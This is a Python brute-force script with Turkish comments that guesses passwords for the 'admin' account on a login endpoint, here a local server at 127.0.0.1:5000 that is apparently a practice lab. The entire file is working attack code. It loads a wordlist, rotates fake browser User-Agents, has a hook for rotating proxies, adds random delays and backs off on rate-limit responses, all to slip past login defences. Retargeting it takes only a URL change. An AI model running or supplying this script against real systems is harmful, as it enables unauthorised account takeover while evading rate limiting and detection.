import requests
import time
import random

# Hedef login endpoint'i
TARGET_URL = "http://127.0.0.1:5000/login"

# Kullanıcı adı sabit (admin)
USERNAME = "admin"

# Farklı User-Agent'lar (gerçekçi görünmesi için)
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (Chrome/91.0.4472.124)",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:89.0) Gecko/20100101 Firefox/89.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (Safari/537.36)",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (Chrome/91.0.4472.124)",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 14_6 like Mac OS X) AppleWebKit/605.1.15",
]

# Proxy listesi (simülasyon)
PROXIES = [
    None,  # Doğrudan bağlantı
    None,  # Doğrudan bağlantı (çoğunluk)
    # Gerçek proxy'ler eklenebilir: "http://proxy1.com:8080", vs
]

def get_random_user_agent():
    """Rastgele User-Agent dön"""
    return random.choice(USER_AGENTS)

def get_random_proxy():
    """Rastgele proxy dön (çoğunlukla doğrudan bağlantı)"""
    return random.choice(PROXIES)

# Wordlist dosyasından şifreleri yükle (gerçekçi)
try:
    with open("wordlist.txt", "r") as f:
        password_list = [line.strip() for line in f.readlines() if line.strip()]
    print(f"[*] {len(password_list)} şifre yüklendi (wordlist.txt'den)")
except FileNotFoundError:
    print("[!] wordlist.txt dosyası bulunamadı!")
    password_list = ["password", "123456", "admin"]  # Yedek liste

def brute_force():
    print("[*] Brute force saldırısı başlıyor...\n")
    
    for i, pwd in enumerate(password_list, 1):
        # Rastgele User-Agent seç
        headers = {"User-Agent": get_random_user_agent()}
        
        # Rastgele proxy seç
        proxy = get_random_proxy()
        proxies = {"http": proxy, "https": proxy} if proxy else None
        
        data = {
            "username": USERNAME,
            "password": pwd
        }

        print(f"[TRY {i}/{len(password_list)}] {USERNAME}:{pwd}")
        
        try:
            # Variable zaman gecikmesi (0.5-2 saniye rastgele)
            delay = random.uniform(0.5, 2)
            time.sleep(delay)
            
            response = requests.post(TARGET_URL, data=data, timeout=5, headers=headers, proxies=proxies)
            
            if "Login başarılı" in response.text:
                print(f"\n[SUCCESS] Şifre bulundu! -> {USERNAME}:{pwd}")
                return
            elif response.status_code == 429:
                print(f"[BLOCKED] Rate limit! Bekleyiniz...")
                time.sleep(10)  # Rate limit varsa daha uzun bekle
            else:
                print(f"[FAIL] Deneme başarısız")
        
        except requests.exceptions.ConnectionError:
            print("[ERROR] Sunucuya bağlanılamıyor! Lütfen server.py'yi çalıştırın.")
            return
        except requests.exceptions.Timeout:
            print("[ERROR] Zaman aşımı! Sunucu yanıt vermiyor.")
            return
        except Exception as e:
            print(f"[ERROR] Bir hata oluştu: {e}")
            return

    print("\n[!] Liste içindeki hiçbir şifre doğru çıkmadı.")

if __name__ == "__main__":
    brute_force()
